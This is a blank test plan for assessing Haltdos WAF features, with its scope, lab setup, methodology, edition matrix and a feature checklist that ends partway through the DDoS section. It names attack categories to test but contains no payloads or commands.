# Haltdos WAF Feature Assessment & Testing Document

**SECURITY ASSESSMENT TEST PLAN**

**Haltdos WAF**

Feature Assessment & Testing Document

Community, Professional and Enterprise editions. Documentation baseline: Haltdos v9 (with v8/v7/v6 pages where v9 was unavailable).

|                                  |                                                                    |
|----------------------------------|--------------------------------------------------------------------|
| Document status                  | Test plan. No test has been executed. All result fields are blank. |
| Prepared                         | 22 November 2026                                                   |
| Total test cases                 | 197 (197 checklist features)                                       |
| Organization / system under test |                                                                    |
| Haltdos edition and version      |                                                                    |
| Assessor(s)                      |                                                                    |
| Test window                      |                                                                    |
| Classification                   | CONFIDENTIAL. Authorized security testing only.                    |

## Contents

1. Cover Page
2. Document Purpose
3. Scope of Assessment
4. Haltdos WAF Edition and Version Information
5. Testing Environment and Prerequisites
6. Testing Methodology
7. Feature Availability Matrix
8. Complete WAF Feature Testing Checklist (areas A to K)
9. Detailed Test Cases (9.1 to 9.11)
10. Advanced Evasion and False-Positive Testing
11. Logging and Monitoring Assessment
12. Performance and Availability Assessment
13. Overall Test Summary
14. Findings and Recommendations
15. Official Documentation Sources

# 2. Document Purpose

This document is a practical, ready-to-use plan for testing the security features of a Haltdos Web Application Firewall (WAF/WAAP) deployment, from basic signature protection to Enterprise-only advanced controls. A security engineer can execute it test by test, record evidence, and produce a status for every feature without writing additional test cases.

It is a feature assessment, not a research paper. Every feature, rule type and setting named here was taken from the official Haltdos documentation (docs.haltdos.com) as read during preparation. Where the documentation was silent, inconsistent or unavailable, the item is marked NOT STATED or NOT VERIFIED rather than assumed.

### How to use this document

- Complete Section 4 and Section 5 first (edition, version, environment).

- Work through the Master Checklist (Section 8). Each row points to the test cases that cover it.

- Execute test cases in Section 9, then Sections 10 to 12. Fill Actual Outcome, Evidence, Testing Status and Remarks by hand.

- Summarize in Section 13 and record findings in Section 14.

### What this document does NOT claim

- No feature has been tested. Expected Results are written before testing and must not be edited afterwards.

- A feature being documented does not mean it is enabled or licensed in your deployment.

- A request being logged is not the same as a request being blocked (Haltdos defaults Operational Mode to RECORD).

- A WAF blocking an attack does not make the backend application secure.

# 3. Scope of Assessment

### In scope

| **Area**                                  | **Coverage**                                                                                                                                                                                            |
|-------------------------------------------|---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| A. Core WAF protection                    | Signatures (SQLi, XSS, command injection, RCE, LFI, RFI, traversal, XXE where supported, XML/JSON limits), CSRF, OWASP Top 10, CVE/virtual patching, custom signatures, ML, paranoia, operational modes |
| B. Rules and policies                     | Firewall, Form, Whitelist, Rate Limit, Response, Behavior, Tamper, Correlation, Deception, Script, Log, Defacement, Error rules; priorities, conditions, regex, variables, exceptions, staging          |
| C. Script security / traffic manipulation | Script Rules, header and cookie manipulation, masking (log vs response), IP transparency, information hiding, transform and redirect rules                                                              |
| D. Bot and anti-automation                | Crawlers, bot rate/burst, Tor, proxy, reputation, fingerprint, token, captcha/crypto challenges                                                                                                         |
| E. DDoS and traffic                       | L7 rate-based protection (controlled), geo, IP lists, limits, methods, IPv6, threat intel                                                                                                               |
| F. API / web services                     | JSON/XML policy, API auth, WebSocket, rate limits, malformed/oversized input                                                                                                                            |
| G. File upload / antivirus                | Extension, MIME, size, internal and ICAP antivirus, EICAR                                                                                                                                               |
| H. SSL/TLS                                | Offloading, ciphers, versions, client certificates, redirects, upstream TLS                                                                                                                             |
| I. Advanced protection                    | Positive/negative model, virtual patching, ML, defacement, deception, response filtering, profiles                                                                                                      |
| J. Load balancing (separate)              | Health monitors, algorithms, failover, persistence, caching, compression, HA                                                                                                                            |
| K. Monitoring / integration               | Incidents, access logs, dashboards, reports, syslog, SIEM/SOAR/API, audit, alerts                                                                                                                       |

### Out of scope

- Volumetric L3/L4 DDoS, stress or destructive testing, and any testing of production systems without written approval.

- Penetration testing of the protected application itself (only WAF behaviour is assessed).

- Haltdos DDoS scrubbing, CDN, DNS and GSLB products, except where noted as a separate module.

### Safety rules

- Use only an authorized lab or approved staging environment; obtain written permission before any test.

- Use non-destructive, inert payloads. Do not run exploit code against real systems. Keep load tests small and bounded as written.

- EICAR and similar files only in an isolated lab. Never use real credentials, real card numbers or personal data.

# 4. Haltdos WAF Edition and Version Information

### 4.1 Documentation baseline

The Haltdos documentation site offers versions v9 (current), v8, v7 and v6 and separate sections for Community, Professional, Enterprise, Cloud and MSSP. Professional and Community documentation is maintained separately from Enterprise. Where a v9 page could not be read, an earlier version was used; each test case states its reference URL, and the Section 15 list shows versions read.

### 4.2 Deployment facts found in official or partner pages

| **Edition**       | **Facts found (source in Section 15)**                                                                                                                                                                                                                                                                                                                      |
|-------------------|-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| Community (CE)    | Free; GUI on port 9000; license activation by e-mail OTP; one FQDN and one security profile per comparison table; CE features page lists GUI configuration, incident management, geo fencing, bot protection, built-in and custom signatures, load balancing.                                                                                               |
| Professional (PE) | Pay-as-you-use (first 100K requests free, then USD 30 per million per the marketplace listing and Haltdos page); GUI on port 9000; unlimited websites, one security profile per FQDN.                                                                                                                                                                       |
| Enterprise        | Unlimited websites and profiles; advanced dashboards, reporting, SIEM/SOAR/API, HA, AI detection, virtual patching, AV scanning, response filtering, anti-defacement, correlation, decoys, client certificate management and advanced bot protection per the comparison table. Enterprise licensing/add-on terms were NOT STATED (product page unreadable). |

### 4.3 System under test (complete before testing)

| **Item**                                             | **Value** |
|------------------------------------------------------|-----------|
| Edition (Community / Professional / Enterprise)      |           |
| Product version / build                              |           |
| Deployment (appliance, VM, cloud, container)         |           |
| Licence status and expiry                            |           |
| Add-on modules (AV, threat feeds, bot SDK, DDoS, ML) |           |
| Signature version and last update                    |           |
| Number of nodes / HA mode                            |           |
| Listener(s) and security profile(s) under test       |           |

# 5. Testing Environment and Prerequisites

### 5.1 Reference topology

Client (tester) -\> Haltdos WAF listener (https://\<WAF\>) -\> origin lab application. The origin must log every request it receives (timestamp, method, URI, headers, source IP) so that 'did it reach the backend?' can be answered for every test.

### 5.2 Required components

| **Component**         | **Requirement**                                                                                                                                                                                                                              |
|-----------------------|----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| Haltdos WAF           | Instance with at least one listener, a security profile and licence for features under test; admin access to Incidents.                                                                                                                      |
| Origin application(s) | \(1\) Echo/logging service returning request details (e.g. small Flask/Node app or httpbin). (2) Intentionally vulnerable app such as OWASP Juice Shop or DVWA. (3) Upload endpoint, JSON and XML endpoints, WebSocket endpoint, login form. |
| Test tooling          | curl, Burp Suite Community/Pro, OWASP ZAP, Python 3, openssl, testssl.sh, nmap, wscat/websocat, hey/ab/wrk/k6 (bounded), Wireshark.                                                                                                          |
| Support systems       | Syslog collector, ICAP/ClamAV server (optional), SMTP/webhook receiver, NTP-synchronized clocks.                                                                                                                                             |
| Clients               | At least two source IPs and (for geo/Tor tests) lab-approved sources in other countries or via Tor/VPN; an IPv6 client.                                                                                                                      |
| Documents             | Written approval, test window, rollback plan, contact list.                                                                                                                                                                                  |

### 5.3 Placeholders used in procedures

- \<WAF\> = WAF listener hostname or IP; \<origin-ip\> = origin address; lab-host.example = lab-controlled callback host.

- Endpoints such as /search, /login, /upload, /api/items, /ping, /ws are examples: adapt to the lab application.

### 5.4 Baseline preparation

- Set the profile Operational Mode explicitly (documented default is RECORD, which logs but does not block).

- Record the default configuration (export or screenshots) before starting; deploy changes after each setting change.

- Confirm clock sync across client, WAF and origin.

# 6. Testing Methodology

### 6.1 Test flow per feature

| **\#** | **Scenario**                | **What is checked**                                                                                            |
|--------|-----------------------------|----------------------------------------------------------------------------------------------------------------|
| 1      | Normal / legitimate traffic | Baseline request is allowed and its response is recorded.                                                      |
| 2      | Malicious traffic           | Attack request is detected.                                                                                    |
| 3      | Evasion                     | Encoding, case, content-type and protocol variants (Section 10).                                               |
| 4      | False positives             | Legitimate but unusual input is not blocked (Section 10).                                                      |
| 5      | Logging                     | The correct event, category (DROP / RECORD / ERROR / HEALTH / LOG), rule and fields exist (Sections 9.11, 11). |
| 6      | Mitigation                  | The configured action is applied (drop, challenge, redirect, tarpit, blacklist, etc.).                         |
| 7      | Backend verification        | Origin log confirms whether blocked traffic reached the origin.                                                |
| 8      | Performance                 | Latency and behaviour under controlled load (Section 12).                                                      |

### 6.2 Operational mode discipline

Haltdos profile Operational Mode has three documented values: MITIGATION (matching requests are dropped), RECORD (default; would-be drops are captured as Record Events but forwarded) and BYPASS (no rule filtering). Each security test states the mode it needs. Never mark a block test as Pass based on a RECORD event.

### 6.3 Do-not-confuse register

| **Do not treat as the same**                                  | **Explanation / how this plan separates them**                                                                                                                                                 |
|---------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| Documented vs enabled vs licensed                             | Check the edition matrix, then check the UI. Mark Not Applicable if absent.                                                                                                                    |
| Logged vs blocked                                             | Verify with the response, the DROP vs RECORD category and the origin log.                                                                                                                      |
| WAF blocks vs app secure                                      | A blocked payload does not remove the vulnerability. Record bypass paths (Section 10).                                                                                                         |
| Credential masking vs sensitive response-data masking         | Log Rules mask values in WAF logs (KB 1011). Response Rules replace content in responses (KB 1057). Tamper Rules transform form fields in the browser (KB 1080). See the tests in Section 9.3. |
| Script Rules vs XSS signatures                                | Script Rules are customer-written Lua logic returning 1 to trigger an action. XSS signatures are built-in rules. Different tests.                                                              |
| Masking vs filtering vs header modification vs transformation | See Table 6.4.                                                                                                                                                                                 |

### 6.4 Traffic-manipulation terms used in this document

| **Term**                 | **Haltdos mechanism (documented)**                                            | **Test focus**                                  |
|--------------------------|-------------------------------------------------------------------------------|-------------------------------------------------|
| Masking                  | Log Rules (logs); Response Rule replace options for card/SSN (responses)      | Value hidden, structure kept; origin unaffected |
| Filtering                | Response Rules (find/replace, empty response); Transform: Remove Argument     | Content removed or replaced                     |
| Header modification      | Header Rules (add/overwrite/remove header or cookie)                          | Request vs response phase                       |
| Traffic transformation   | Transform Rules (XML\<-\>JSON, HTML encode, set/replace); Redirectional rules | Origin receives altered data                    |
| Encryption / obfuscation | Tamper Rules (Encrypt, Obfuscate, Hash)                                       | Browser-side field protection                   |

### 6.5 Status definitions

| **Status**     | **Meaning**                                                                                           |
|----------------|-------------------------------------------------------------------------------------------------------|
| Not Tested     | Not executed yet. Leave unchecked if you have not run it.                                             |
| Pass           | Actual outcome matches the Expected Result and all evidence is attached.                              |
| Fail           | Actual outcome differs from Expected Result (for example an attack reaches the origin in MITIGATION). |
| Partially Pass | Some sub-steps pass and others fail; explain in Remarks.                                              |
| Not Applicable | Feature unavailable in this edition or version, or not licensed; state why.                           |

### 6.6 Evidence rules

- Screenshot or save: request/response (curl -i output or Burp item), the Incident entry with rule ID and timestamp, the origin log line, and the configuration screen used.

- Name evidence files with the test ID (for example WAF-014_incident.png).

- Do not edit Expected Results after testing starts. Use Remarks for deviations.

### 6.7 Severity scale for findings (Section 14)

| **Severity** | **Definition**                                                                                                           |
|--------------|--------------------------------------------------------------------------------------------------------------------------|
| Critical     | Attack class passes the WAF in MITIGATION and reaches the origin with demonstrable impact, or sensitive data is exposed. |
| High         | Documented protection not working, or an easy generic bypass.                                                            |
| Medium       | Partial coverage, misconfiguration-prone default or logging gap.                                                         |
| Low          | Cosmetic or documentation inconsistency.                                                                                 |
| Info         | Observation or edition limitation.                                                                                       |

# 7. Feature Availability Matrix

Source: Haltdos official Feature Comparison page (https://docs.haltdos.com/professional/comparison/). Values are reproduced as published; they describe what the vendor lists, not what is enabled in your deployment. Verify each in the UI.

| **Feature**                                     | **Community**           | **Professional**        | **Enterprise**                   |
|-------------------------------------------------|-------------------------|-------------------------|----------------------------------|
| Websites / FQDN                                 | 1                       | Unlimited               | Unlimited                        |
| Security profiles                               | 1                       | 1 per FQDN              | Unlimited                        |
| Incident / attack info                          | Yes                     | Yes                     | Yes                              |
| Periodic threat intel                           | Yes                     | Yes                     | Yes                              |
| Dashboards & analytics                          | Single, limited (1 day) | Single, limited (1 day) | Advanced, multiple, customizable |
| Reporting                                       | No                      | No                      | Yes (in-built, customizable)     |
| Two-factor authentication                       | No                      | No                      | Yes                              |
| SIEM integration                                | No (see note 1)         | No                      | Yes                              |
| SOAR integration                                | No                      | No                      | Yes                              |
| API integration (XML/JSON)                      | No                      | No                      | Yes                              |
| Custom threat intel (3rd party)                 | No                      | No                      | Yes                              |
| E-mail notification                             | No                      | No                      | Yes                              |
| AAA (TACACS+/RADIUS)                            | No                      | No                      | Yes                              |
| Export IOCs (STIX/TAXII)                        | No                      | No                      | Yes                              |
| Identity mgmt (AD/SAML/LDAP/TOTP)               | No                      | No                      | Yes                              |
| Backup / storage                                | No                      | No                      | Yes                              |
| High availability                               | No                      | No                      | Yes                              |
| IP blacklist / whitelist                        | Yes                     | Yes                     | Yes                              |
| Global IP whitelist / blacklist                 | No                      | No                      | Yes                              |
| Geo fencing                                     | Yes                     | Yes                     | Yes                              |
| Rate limiting                                   | Yes                     | Yes                     | Yes                              |
| L7 DDoS protection                              | Yes                     | Yes                     | Yes                              |
| Malicious source protection                     | Basic                   | Comprehensive           | Advanced                         |
| Anti-automation protection                      | Basic                   | Comprehensive           | Advanced                         |
| Bot management                                  | Yes                     | Yes                     | Yes                              |
| Haltdos rulesets                                | Comprehensive           | Comprehensive           | Advanced                         |
| API & WebSocket protection                      | Yes                     | Yes                     | Yes                              |
| SSL/TLS management                              | Yes                     | Yes                     | Yes                              |
| Device fingerprinting                           | Yes                     | Yes                     | Advanced                         |
| Request header management                       | Yes                     | Yes                     | Yes                              |
| URL redirection rules                           | Yes                     | Yes                     | Yes                              |
| Negative security model                         | Yes                     | Yes                     | Yes                              |
| Positive security model                         | No                      | Yes                     | Yes                              |
| Custom error page handling                      | No                      | Yes                     | Yes                              |
| XML & JSON policy management                    | No                      | Yes                     | Yes                              |
| CAPTCHA challenge                               | No                      | Yes                     | Yes                              |
| AI-based attack detection / mitigation          | No                      | No                      | Yes                              |
| Virtual patching                                | No                      | No                      | Yes                              |
| Mobile app protection (Anti-BOT SDK)            | No                      | No                      | Yes                              |
| AV scanning                                     | No                      | No                      | Yes                              |
| Security breach prevention / response filtering | No                      | No                      | Yes                              |
| Anti-tampering / defacement protection          | No                      | No                      | Yes                              |
| Correlation engine                              | No                      | No                      | Yes                              |
| Decoys vs advanced bots/crawlers                | No                      | No                      | Yes                              |
| Client certificate access management            | No                      | No                      | Yes                              |
| Advanced bot protection (crypto challenge)      | No                      | No                      | Yes                              |
| Load balancing algorithms                       | Yes                     | Yes                     | Advanced                         |
| Server health monitoring                        | Yes                     | Yes                     | Yes                              |
| Fail-over management                            | Yes                     | Yes                     | Yes                              |
| Custom webpages                                 | No                      | Yes                     | Yes                              |
| Upstream TLS protocol selection                 | No                      | Yes                     | Yes                              |
| Caching                                         | No                      | Yes                     | Yes                              |
| Compression                                     | No                      | Yes                     | Yes                              |
| Advanced load balancing                         | No                      | No                      | Yes                              |
| TCP optimization                                | No                      | No                      | Yes                              |

### Notes and conflicts

- Note 1: the Community product page lists SIEM integration while the documentation comparison table says No. Treat as unresolved; test and record.

- The comparison table does not list these documented items by edition: Script Rules, Tamper Rules, Response Rules, Behavior Rules, Log Rules, Defacement/Error rule pages, Learning/Discovery, Rule Staging, Transform/Variable rules, TLS fingerprinting. Their edition is NOT STATED; the master checklist marks them NS.

- Support, licensing and add-on modules (for example Mobile SDK, DDoS app, threat feeds, AV) may be separately licensed; the Enterprise product page could not be read, so add-on terms are NOT STATED.

- The Professional SSL page documents offloading, certificate, cipher suite, session caching and timeout only; it lists no client-certificate or upstream TLS options, which conflicts with the comparison table row 'Upstream TLS protocol selection: Yes'.

### Documentation status legend (used in the master checklist)

| **Code**          | **Meaning**                                                                                                                       |
|-------------------|-----------------------------------------------------------------------------------------------------------------------------------|
| V9 / V8 / V7 / V6 | Documented on that documentation version's page (read during preparation).                                                        |
| KB                | Documented in a Haltdos Knowledge Base article (sampled) or listed by title only; titles-only items are flagged in the test case. |
| CMP               | Listed in the official edition comparison table only.                                                                             |
| NV                | NOT VERIFIED in official documentation; the test gathers evidence.                                                                |

### Edition legend

| **Code**             | **Meaning**                                                                                                                                |
|----------------------|--------------------------------------------------------------------------------------------------------------------------------------------|
| C / P / E            | Community / Professional / Enterprise (combined with +).                                                                                   |
| NS                   | Edition availability not stated in the documentation or comparison table. Do not assume it exists in every edition.                        |
| C+P+E in a test case | No edition restriction was found in the documentation. This is not a guarantee: confirm the feature exists in your edition before testing. |

# 8. Complete WAF Feature Testing Checklist

197 features. The Test IDs column links each feature to test cases in Sections 9 to 12. Status key: NT Not Tested, P Pass, F Fail, PP Partially Pass, NA Not Applicable. Mark only after testing.

## A. Core WAF Protection

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **A1** | SQL Injection (SQLi) | C+P+E | V8 | WAF-002, WAF-004–007 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A2** | Cross-Site Scripting (XSS) | C+P+E | V8 | WAF-010–011, WAF-054 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A3** | Reflected XSS | C+P+E | V8 | WAF-010 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A4** | Stored XSS (request-side detection only) | C+P+E | NV | WAF-011 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A5** | DOM-based XSS (client-side; WAF visibility limited) | NS | NV | WAF-012 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A6** | OS Command Injection | C+P+E | V8 | WAF-013 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A7** | Remote Code Execution (RCE) | C+P+E | V8 | WAF-014 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A8** | Local File Inclusion (LFI) | C+P+E | V8 | WAF-015 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A9** | Remote File Inclusion (RFI) | C+P+E | V8 | WAF-016 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A10** | Path / Directory Traversal | C+P+E | KB | WAF-015 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A11** | XML External Entity (XXE) | NS | NV | WAF-017 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A12** | XML Bomb / oversized XML structures | P+E | KB | WAF-018 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A13** | JSON Injection | P+E | KB | WAF-019 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A14** | Cross-Site Request Forgery (CSRF) | NS | V9 | WAF-020, WAF-060 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A15** | Server-side attack signatures (OS / framework groups) | C+P+E | V8 | WAF-004, WAF-013–015, WAF-021 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A16** | OWASP Top 10 protection | C+P+E | V9 | WAF-022 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A17** | CVE-based protection and virtual patching | E | CMP | WAF-023 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A18** | Signature-based detection | C+P+E | V8 | WAF-004, WAF-010, WAF-024, WAF-130 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A19** | Custom signatures | C+P+E | V9 | WAF-025 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A20** | Zero-day / machine-learning detection | E | V9 | WAF-026, WAF-135 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A21** | LibInjection-based validation | NS | V9 | WAF-008 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A22** | Paranoia levels (Low/Medium/High/Under Attack) | NS | V9 | WAF-009 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A23** | Operational modes (Mitigation / Record / Bypass) | NS | V9 | WAF-001–003 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A24** | Application-context profile settings (framework, language, DB, OS) | NS | V9 | WAF-027, WAF-134 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **A25** | Signature status lifecycle (PROD/STAGED/AUTO/DISABLED) and updates | NS | V8 | WAF-021, WAF-024 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## B. WAF Rules and Custom Policies

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **B1** | Firewall Rules | C+P+E | V9 | WAF-025, WAF-028–029 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B2** | Form Rules (positive model) | P+E | V9 | WAF-030–031, WAF-117, WAF-131 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B3** | Whitelist Rules | C+P+E | V9 | WAF-032 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B4** | Rate Limit Rules | C+P+E | V8 | WAF-034–035, WAF-080, WAF-104, WAF-107 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B5** | Response Rules | E | V8 | WAF-036 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B6** | Behavior Rules | NS | V9 | WAF-037 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B7** | Tamper Rules | E | V8 | WAF-038 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B8** | Correlation Rules | E | V8 | WAF-039 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B9** | Deception Rules | E | V9 | WAF-040 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B10** | Script Rules (Developer Script Rules, Lua) | NS | V9 | WAF-051 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B11** | Log Rules | NS | V8 | WAF-041 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B12** | Defacement Rules | E | V8 | WAF-042 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B13** | Error Rules / custom error pages | P+E | V9 | WAF-043, WAF-050, WAF-132 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B14** | Rule priorities (ordering) | NS | V9 | WAF-028 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B15** | Rule conditions (locations, operators, AND logic) | NS | V9 | WAF-028, WAF-030, WAF-044 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B16** | Regex matching in rules | NS | V9 | WAF-044–045 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B17** | Request-phase vs response-phase matching | NS | V9 | WAF-044 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B18** | Custom variables (scopes, variable rules) | NS | V6 | WAF-046 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B19** | Exceptions / whitelisting of signatures | C+P+E | V9 | WAF-032–033 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B20** | Rule staging (Staged vs Production) | NS | V7 | WAF-047 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B21** | Rule action behaviours (Drop, Record, Bypass, Redirect, Captcha, Tarpit, Blacklist, etc.) | NS | V9 | WAF-029, WAF-034–035, WAF-048–049 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **B22** | Global whitelist rules (cross-application) | E | V9 | WAF-033 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## C. Script Security and Traffic Manipulation

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **C1** | Script Rules (Lua request/response scripting) | NS | V9 | WAF-051–053 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C2** | Script injection detection (request-side) | C+P+E | NV | WAF-054 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C3** | Malicious JavaScript detection | NS | NV | WAF-055 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C4** | Browser-side script protection (Tamper / man-in-the-browser) | E | KB | WAF-038 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C5** | Script modification / filtering of responses | NS | NV | WAF-056 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C6** | Request header manipulation | C+P+E | KB | WAF-057 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C7** | Response header manipulation | C+P+E | KB | WAF-053, WAF-058 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C8** | Custom header injection | C+P+E | KB | WAF-057–058 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C9** | Cookie manipulation (add/overwrite/remove, flags, signing) | NS | V9 | WAF-059–060 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C10** | Credential masking (in WAF logs) | NS | KB | WAF-041, WAF-063 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C11** | Password masking (in WAF logs) | NS | KB | WAF-041, WAF-063 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C12** | Credit card number masking (response) | E | KB | WAF-061 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C13** | Sensitive information masking (response) | E | KB | WAF-061–063 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C14** | SSN / PII masking (response) | E | KB | WAF-062 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C15** | Sensitive response-data filtering | E | KB | WAF-061–063 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C16** | IP transparency | NS | KB | WAF-064 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C17** | Client IP preservation / client IP location | NS | V9 | WAF-064–065 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C18** | Traffic masking and information hiding | NS | V9 | WAF-058, WAF-066 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C19** | Server information disclosure prevention | NS | KB | WAF-066 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C20** | Error message masking | P+E | KB | WAF-043 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C21** | Transform rules (XML<->JSON, HTML encode, set/replace, remove argument) | NS | V9 | WAF-067 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C22** | Variable rules / immutable fields | NS | KB | WAF-037, WAF-046 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C23** | Redirection and URL rewriting rules | C+P+E | V9 | WAF-068 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **C24** | Upstream (routing) rules | NS | V7 | WAF-069 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## D. Bot Protection and Anti-Automation

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **D1** | Legitimate (allowed) crawler handling | C+P+E | V7 | WAF-070 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D2** | Malicious (bad) crawler blocking | C+P+E | V7 | WAF-070 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D3** | Suspicious crawler handling (rate limited) | C+P+E | V7 | WAF-070 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D4** | Bot detection / BOT management | C+P+E | CMP | WAF-071, WAF-079 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D5** | Advanced bot protection | E | V7 | WAF-075 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D6** | Device / browser fingerprinting | C+P+E (adv: E) | V7 | WAF-075 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D7** | CAPTCHA challenges | P+E | V7 | WAF-077–078 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D8** | Cryptographic challenges | E | V7 | WAF-077–078 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D9** | Token validation | E | V7 | WAF-076 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D10** | Tor traffic handling | NS | V7 | WAF-072 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D11** | Anonymous proxy detection | NS | V7 | WAF-073 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D12** | Bad reputation IP detection (Threat Stream) | NS | V7 | WAF-074, WAF-094 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D13** | Automated scraping protection | NS | KB | WAF-079 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D14** | Brute-force protection | NS | KB | WAF-080 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D15** | Bot request-rate limiting | NS | V7 | WAF-071 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D16** | Bot burst limiting | NS | V7 | WAF-071 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D17** | Human verification challenge (profile setting) | NS | V9 | WAF-077 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D18** | Fingerprint / token settings (rooted device, emulator, token name/location) | E | V7 | WAF-075 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D19** | Challenge thresholds (captcha / crypto failed & unanswered) | NS | V7 | WAF-078 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D20** | Mobile app protection (Anti-BOT Mobile SDK) | E | CMP | WAF-082 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **D21** | TLS fingerprinting (JA3 / JA4) | NS | V9 | WAF-081 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## E. DDoS and Traffic Protection

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **E1** | Layer 7 DDoS protection | C+P+E | CMP | WAF-083 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E2** | HTTP flood protection (rate-based, controlled) | C+P+E | CMP | WAF-083 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
